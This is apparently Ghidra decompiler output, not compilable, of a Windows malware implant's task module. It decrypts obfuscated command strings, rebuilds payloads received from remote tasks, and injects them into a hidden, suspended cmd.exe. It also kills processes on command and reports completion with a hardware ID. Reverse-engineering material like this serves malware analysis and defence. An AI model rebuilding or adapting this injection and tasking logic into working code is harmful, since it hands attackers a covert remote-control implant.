/*
 * agent/tasks.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 6   range: 0x140022700 - 0x140023a00
 *
 * decrypted strings in this module:
 *   0x1400228f0  "C:\Windows\System32\cmd.exe"
 *   0x140022985  "closetask"
 *   0x1400229c9  "task_done;"
 *   0x140022a0b  "update"
 *   0x140022a4d  "param;"
 *   0x140022a82  "version;"
 *   0x140022ab7  "type;"
 *   0x140022afb  "createtask"
 *   0x140022b30  "task_id;"
 *   0x140022b65  "task;"
 *   0x14002338e  "task_done;"
 *   0x140023544  "task"
 *   0x14002357b  "closetask"
 *   0x1400235b0  "task_id;"
 */

/* ---- tasks_spawn_cmd @ 0x140022700 ---- */
undefined1 tasks_spawn_cmd(short *param_1,uint param_2,LPCSTR param_3,DWORD *param_4)

{
  byte bVar1;
  BOOL BVar2;
  LPCSTR lpString2;
  int local_1b8;
  _PROCESS_INFORMATION local_1a8;
  short *local_190;
  DWORD *local_188;
  LPCSTR local_180;
  undefined4 local_174;
  _STARTUPINFOA local_170;
  CHAR local_108 [264];
  
  if ((param_1 != (short *)0x0) && (param_2 != 0)) {
    local_174 = 2;
    local_190 = param_1;
    local_188 = param_4;
    local_180 = param_3;
    for (local_1b8 = 1; local_1b8 < 3; local_1b8 = local_1b8 + 1) {
      FUN_140040280((undefined1 *)&local_170,0,0x68);
      local_170.cb = 0x68;
      local_170.dwFlags = 1;
      local_170.wShowWindow = 0;
      FUN_140040280((undefined1 *)&local_1a8,0,0x18);
      lpString2 = (LPCSTR)str_1400228f0() /* "C:\Windows\System32\cmd.exe" */;
      lstrcpynA(local_108,lpString2,0x104);
      BVar2 = CreateProcessA(local_108,(LPSTR)0x0,(LPSECURITY_ATTRIBUTES)0x0,
                             (LPSECURITY_ATTRIBUTES)0x0,0,0x8000004,(LPVOID)0x0,(LPCSTR)0x0,
                             &local_170,&local_1a8);
      if (BVar2 != 0) {
        ResumeThread(local_1a8.hThread);
        Sleep(500);
        bVar1 = FUN_14001f8e0(local_190,param_2,local_1a8.hProcess,local_180);
        if ((bVar1 & 1) != 0) {
          CloseHandle(local_1a8.hThread);
          CloseHandle(local_1a8.hProcess);
          if (local_188 != (DWORD *)0x0) {
            *local_188 = local_1a8.dwProcessId;
          }
          return 1;
        }
        TerminateProcess(local_1a8.hProcess,1);
        CloseHandle(local_1a8.hThread);
        CloseHandle(local_1a8.hProcess);
      }
    }
  }
  return 0;
}

/* ---- str_1400228f0 @ 0x1400228f0 ---- */
longlong str_1400228f0(void)

{
  FUN_1400a4f50(0x1400a79f5,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xb00);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xb00;
}

/* ---- tasks_handle_message @ 0x140022940 ---- */
undefined1 tasks_handle_message(byte *param_1,undefined8 param_2,longlong param_3)

{
  bool bVar1;
  short *lpMem;
  byte *pbVar2;
  byte bVar3;
  int iVar4;
  DWORD dwProcessId;
  BOOL BVar5;
  char *pcVar6;
  HANDLE hHeap;
  undefined1 local_379;
  byte *local_378;
  byte *local_370;
  char *local_360;
  byte *local_358;
  byte *local_350;
  char *local_348;
  DWORD local_338;
  uint local_334;
  HANDLE local_330;
  longlong local_328;
  DWORD local_31c;
  undefined4 local_318;
  undefined2 local_314;
  undefined1 local_312;
  undefined4 local_308;
  undefined2 local_304;
  undefined1 local_302;
  undefined4 local_2f8;
  undefined2 local_2f4;
  undefined4 local_2e8;
  undefined2 local_2e4;
  char *local_2e0;
  char *local_2d8;
  short *local_2d0;
  undefined8 local_2c8;
  undefined2 local_2c0;
  undefined1 local_2be;
  undefined8 local_2b8;
  undefined2 local_2b0;
  undefined1 local_2ae;
  undefined8 local_2a8;
  undefined1 local_2a0;
  undefined8 local_298;
  undefined1 local_290;
  undefined8 local_288;
  undefined2 local_280;
  HANDLE local_278;
  byte *local_270;
  undefined8 local_268;
  DWORD local_25c;
  char local_258 [64];
  byte local_218 [32];
  byte local_1f8 [32];
  byte local_1d8 [64];
  char local_198 [128];
  byte local_118 [256];
  
  local_288 = DAT_1400c8084;
  local_280 = DAT_1400c808c;
  strenc_decrypt((longlong)&local_288,9,&DAT_1400c8108);
  local_2b8 = DAT_1400c8079;
  local_2b0 = DAT_1400c8081;
  local_2ae = DAT_1400c8083;
  strenc_decrypt((longlong)&local_2b8,10,&DAT_1400c8100);
  local_308 = DAT_1400c8072;
  local_304 = DAT_1400c8076;
  local_302 = DAT_1400c8078;
  strenc_decrypt((longlong)&local_308,6,&DAT_1400c80f8);
  local_318 = DAT_1400c806b;
  local_314 = DAT_1400c806f;
  local_312 = DAT_1400c8071;
  strenc_decrypt((longlong)&local_318,6,&DAT_1400c80f0);
  local_298 = DAT_1400c8062;
  local_290 = DAT_1400c806a;
  strenc_decrypt((longlong)&local_298,8,&DAT_1400c80e8);
  local_2e8 = DAT_1400c805c;
  local_2e4 = DAT_1400c8060;
  strenc_decrypt((longlong)&local_2e8,5,&DAT_1400c80e0);
  local_2c8 = DAT_1400c8051;
  local_2c0 = DAT_1400c8059;
  local_2be = DAT_1400c805b;
  strenc_decrypt((longlong)&local_2c8,10,&DAT_1400c80d8);
  local_2a8 = DAT_1400c8048;
  local_2a0 = DAT_1400c8050;
  strenc_decrypt((longlong)&local_2a8,8,&DAT_1400c80d0);
  local_2f8 = DAT_1400c8042;
  local_2f4 = DAT_1400c8046;
  strenc_decrypt((longlong)&local_2f8,5,&DAT_1400c80c8);
  local_328 = param_3;
  local_270 = param_1;
  local_268 = param_2;
  FUN_140040280(local_218,0,0x20);
  FUN_140040280(local_1d8,0,0x40);
  FUN_140040280(local_258,0,0x40);
  FUN_140040280(local_1f8,0,0x20);
  FUN_140040280(local_118,0,0x100);
  pbVar2 = local_270;
  iVar4 = FUN_140002730(local_270,(byte *)&local_2f8,5);
  if (iVar4 == 0) {
    local_378 = local_218;
    local_370 = pbVar2 + 5;
    while( true ) {
      bVar1 = false;
      if ((*local_370 != 0) && (bVar1 = false, *local_370 != 0x3b)) {
        bVar1 = (longlong)local_378 - (longlong)local_218 < 0x1f;
      }
      if (!bVar1) break;
      *local_378 = *local_370;
      local_378 = local_378 + 1;
      local_370 = local_370 + 1;
    }
    *local_378 = 0;
    if (*local_370 == 0x3b) {
      local_370 = local_370 + 1;
    }
    pcVar6 = FUN_140002120((char *)local_370,(char *)&local_2a8);
    if (pcVar6 != (char *)0x0) {
      local_378 = (byte *)local_258;
      local_348 = pcVar6 + 8;
      while( true ) {
        bVar1 = false;
        if ((*local_348 != '\0') && (bVar1 = false, *local_348 != ';')) {
          bVar1 = (longlong)local_378 - (longlong)local_258 < 0x3f;
        }
        if (!bVar1) break;
        *local_378 = *local_348;
        local_378 = local_378 + 1;
        local_348 = local_348 + 1;
      }
      *local_378 = '\0';
    }
    iVar4 = FUN_140002af0(local_218,(byte *)&local_2c8);
    if (iVar4 == 0) {
      iVar4 = FUN_140002730(local_370,(byte *)&local_2e8,5);
      if (iVar4 == 0) {
        local_370 = local_370 + 5;
      }
      local_378 = local_1d8;
      while( true ) {
        bVar1 = false;
        if ((*local_370 != 0) && (bVar1 = false, *local_370 != 0x3b)) {
          bVar1 = (longlong)local_378 - (longlong)local_1d8 < 0x3f;
        }
        if (!bVar1) break;
        *local_378 = *local_370;
        local_378 = local_378 + 1;
        local_370 = local_370 + 1;
      }
      *local_378 = 0;
      if (*local_370 == 0x3b) {
        local_370 = local_370 + 1;
      }
      pcVar6 = FUN_140002120((char *)local_370,(char *)&local_298);
      if (pcVar6 != (char *)0x0) {
        local_378 = local_1f8;
        local_350 = (byte *)(pcVar6 + 8);
        while( true ) {
          bVar1 = false;
          if ((*local_350 != 0) && (bVar1 = false, *local_350 != 0x3b)) {
            bVar1 = (longlong)local_378 - (longlong)local_1f8 < 0x1f;
          }
          if (!bVar1) break;
          *local_378 = *local_350;
          local_378 = local_378 + 1;
          local_350 = local_350 + 1;
        }
        *local_378 = 0;
      }
      pcVar6 = FUN_140002120((char *)local_370,(char *)&local_318);
      if (pcVar6 != (char *)0x0) {
        local_378 = local_118;
        local_358 = (byte *)(pcVar6 + 6);
        while( true ) {
          bVar1 = false;
          if ((*local_358 != 0) && (bVar1 = false, *local_358 != 0x3b)) {
            bVar1 = (longlong)local_378 - (longlong)local_118 < 0xff;
          }
          if (!bVar1) break;
          *local_378 = *local_358;
          local_378 = local_378 + 1;
          local_358 = local_358 + 1;
        }
        *local_378 = 0;
      }
      local_334 = 0;
      local_2d0 = chunkstore_write(local_1d8,local_1f8,local_268,&local_334);
      if ((local_2d0 == (short *)0x0) || (local_334 == 0)) {
        local_379 = 0;
      }
      else {
        local_338 = 0;
        bVar3 = tasks_spawn_cmd(local_2d0,local_334,(LPCSTR)local_118,&local_338);
        lpMem = local_2d0;
        hHeap = GetProcessHeap();
        HeapFree(hHeap,0,lpMem);
        if ((bVar3 & 1) == 0) {
          local_379 = 0;
        }
        else {
          if ((local_258[0] != '\0') && (local_338 != 0)) {
            FUN_1400200a0(local_258,local_338);
          }
          iVar4 = FUN_140002af0(local_118,(byte *)&local_308);
          if (iVar4 == 0) {
            if (((local_328 != 0) && (*(longlong *)(local_328 + 0x140) != 0)) &&
               (*(char *)(local_328 + 0x148) != '\0')) {
              local_360 = local_198;
              local_2d8 = (char *)&local_2b8;
              while (*local_2d8 != '\0' && (longlong)local_360 - (longlong)local_198 < 0x7f) {
                *local_360 = *local_2d8;
                local_360 = local_360 + 1;
                local_2d8 = local_2d8 + 1;
              }
              local_2e0 = (char *)(local_328 + 0x148);
              while (*local_2e0 != '\0' && (longlong)local_360 - (longlong)local_198 < 0x7f) {
                *local_360 = *local_2e0;
                local_360 = local_360 + 1;
                local_2e0 = local_2e0 + 1;
              }
              *local_360 = '\0';
              FUN_1400167e0(*(undefined8 *)(local_328 + 0x140),(longlong)local_198);
            }
            FUN_140021760(0);
                    /* WARNING: Subroutine does not return */
            ExitProcess(0);
          }
          local_379 = 1;
        }
      }
    }
    else {
      iVar4 = FUN_140002af0(local_218,(byte *)&local_288);
      if (iVar4 == 0) {
        if (local_258[0] == '\0') {
          local_379 = 0;
        }
        else {
          dwProcessId = FUN_1400201e0(local_258);
          if (dwProcessId == 0) {
            FUN_140020290(local_258);
            local_379 = 0;
          }
          else {
            local_278 = OpenProcess(0x100000,0,dwProcessId);
            if (local_278 == (HANDLE)0x0) {
              local_31c = GetLastError();
              if ((local_31c == 0x57) || (local_31c == 5)) {
                FUN_140020290(local_258);
                return 0;
              }
            }
            else {
              CloseHandle(local_278);
            }
            local_330 = OpenProcess(0x100001,0,dwProcessId);
            if (local_330 == (HANDLE)0x0) {
              local_25c = GetLastError();
              FUN_140020290(local_258);
              local_379 = 0;
            }
            else {
              BVar5 = TerminateProcess(local_330,1);
              if (BVar5 == 0) {
                CloseHandle(local_330);
                local_379 = 0;
              }
              else {
                WaitForSingleObject(local_330,3000);
                CloseHandle(local_330);
                FUN_140020290(local_258);
                local_379 = 1;
              }
            }
          }
        }
      }
      else {
        local_379 = 0;
      }
    }
  }
  else {
    local_379 = 0;
  }
  return local_379;
}

/* ---- tasks_send_done @ 0x140023350 ---- */
undefined4 tasks_send_done(byte *param_1)

{
  byte bVar1;
  HANDLE hHeap;
  byte *local_c8;
  byte *local_b8;
  byte *local_b0;
  undefined8 local_a8;
  undefined2 local_a0;
  undefined1 local_9e;
  byte *local_90;
  byte local_88 [128];
  
  local_a8 = DAT_1400c8079;
  local_a0 = DAT_1400c8081;
  local_9e = DAT_1400c8083;
  strenc_decrypt((longlong)&local_a8,10,&DAT_1400c8100);
  if (param_1 != (byte *)0x0) {
    local_90 = param_1;
    bVar1 = tasks_handle_message(param_1,param_1 + 0x100,(longlong)param_1);
    if (((bVar1 & 1) != 0) && (param_1[0x148] != 0)) {
      local_c8 = local_88;
      local_b0 = (byte *)&local_a8;
      while (*local_b0 != 0 && (longlong)local_c8 - (longlong)local_88 < 0x7f) {
        *local_c8 = *local_b0;
        local_c8 = local_c8 + 1;
        local_b0 = local_b0 + 1;
      }
      local_b8 = param_1 + 0x148;
      while (*local_b8 != 0 && (longlong)local_c8 - (longlong)local_88 < 0x7f) {
        *local_c8 = *local_b8;
        local_c8 = local_c8 + 1;
        local_b8 = local_b8 + 1;
      }
      *local_c8 = 0;
      FUN_1400167e0(*(undefined8 *)(param_1 + 0x140),(longlong)local_88);
    }
    hHeap = GetProcessHeap();
    HeapFree(hHeap,0,param_1);
  }
  return 0;
}

/* ---- tasks_create @ 0x140023510 ---- */
/* WARNING: Removing unreachable block (ram,0x0001400238fb) */

void tasks_create(byte *param_1,undefined8 param_2)

{
  bool bVar1;
  int iVar2;
  char *pcVar3;
  HANDLE pvVar4;
  byte *lpParameter;
  byte *local_120;
  undefined4 local_118;
  undefined1 local_114;
  byte *local_108;
  byte *local_100;
  byte *local_f8;
  byte *local_f0;
  byte *local_e8;
  byte *local_e0;
  byte *local_d8;
  byte *local_d0;
  byte *local_c8;
  byte *local_c0;
  undefined8 local_b8;
  undefined1 local_b0;
  undefined8 local_a8;
  undefined2 local_a0;
  HANDLE local_90;
  char *local_88;
  undefined8 local_80;
  byte local_78 [32];
  byte local_58 [72];
  
  local_118 = DAT_1400c808e;
  local_114 = DAT_1400c8092;
  strenc_decrypt((longlong)&local_118,4,&DAT_1400c8110);
  local_a8 = DAT_1400c8084;
  local_a0 = DAT_1400c808c;
  strenc_decrypt((longlong)&local_a8,9,&DAT_1400c8108);
  local_b8 = DAT_1400c8048;
  local_b0 = DAT_1400c8050;
  strenc_decrypt((longlong)&local_b8,8,&DAT_1400c80d0);
  if ((param_1 != (byte *)0x0) &&
     (local_108 = param_1, local_80 = param_2, iVar2 = FUN_140002730(param_1,(byte *)&local_118,4),
     iVar2 == 0)) {
    local_d8 = local_108 + 5;
    FUN_140040280(local_78,0,0x20);
    local_e0 = local_78;
    while( true ) {
      bVar1 = false;
      if ((*local_d8 != 0) && (bVar1 = false, *local_d8 != 0x3b)) {
        bVar1 = (longlong)local_e0 - (longlong)local_78 < 0x1f;
      }
      if (!bVar1) break;
      *local_e0 = *local_d8;
      local_e0 = local_e0 + 1;
      local_d8 = local_d8 + 1;
    }
    *local_e0 = 0;
    pcVar3 = FUN_140002120((char *)local_108,(char *)&local_b8);
    FUN_140040280(local_58,0,0x40);
    if (pcVar3 != (char *)0x0) {
      local_120 = (byte *)(pcVar3 + 8);
      local_e8 = local_58;
      while( true ) {
        bVar1 = false;
        if ((*local_120 != 0) && (bVar1 = false, *local_120 != 0x3b)) {
          bVar1 = (longlong)local_e8 - (longlong)local_58 < 0x3f;
        }
        if (!bVar1) break;
        *local_e8 = *local_120;
        local_120 = local_120 + 1;
        local_e8 = local_e8 + 1;
      }
      *local_e8 = 0;
    }
    if (local_58[0] != 0) {
      iVar2 = FUN_140002af0(local_78,(byte *)&local_a8);
      if (iVar2 != 0) {
        iVar2 = FUN_14001ffa0(local_58);
        if (iVar2 != 0) {
          return;
        }
        FUN_140020030((longlong)local_58);
      }
      pvVar4 = GetProcessHeap();
      lpParameter = HeapAlloc(pvVar4,8,0x188);
      if (lpParameter != (byte *)0x0) {
        *(undefined8 *)(lpParameter + 0x140) = local_80;
        local_c0 = local_108;
        local_f0 = lpParameter;
        while (*local_c0 != 0 && (longlong)local_f0 - (longlong)lpParameter < 0xff) {
          *local_f0 = *local_c0;
          local_f0 = local_f0 + 1;
          local_c0 = local_c0 + 1;
        }
        *local_f0 = 0;
        FUN_140023a00();
        local_88 = s_K__00000000_1400ab01d + 3;
        local_c8 = (byte *)(s_K__00000000_1400ab01d + 3);
        local_f8 = lpParameter + 0x100;
        while (*local_c8 != 0 && (longlong)local_f8 - (longlong)(lpParameter + 0x100) < 0x3f) {
          *local_f8 = *local_c8;
          local_f8 = local_f8 + 1;
          local_c8 = local_c8 + 1;
        }
        *local_f8 = 0;
        local_100 = lpParameter + 0x148;
        local_d0 = local_58;
        while (*local_d0 != 0 && (longlong)local_100 - (longlong)(lpParameter + 0x148) < 0x3f) {
          *local_100 = *local_d0;
          local_100 = local_100 + 1;
          local_d0 = local_d0 + 1;
        }
        *local_100 = 0;
        local_90 = CreateThread((LPSECURITY_ATTRIBUTES)0x0,0,tasks_send_done,lpParameter,0,
                                (LPDWORD)0x0);
        if (local_90 == (HANDLE)0x0) {
          pvVar4 = GetProcessHeap();
          HeapFree(pvVar4,0,lpParameter);
        }
        else {
          CloseHandle(local_90);
        }
      }
    }
  }
  return;
}

/* ---- FUN_140023a00 @ 0x140023a00 ---- */
undefined1 * FUN_140023a00(void)

{
  hwid_volume_serial();
  return s_K__00000000_1400ab01d + 3;
}

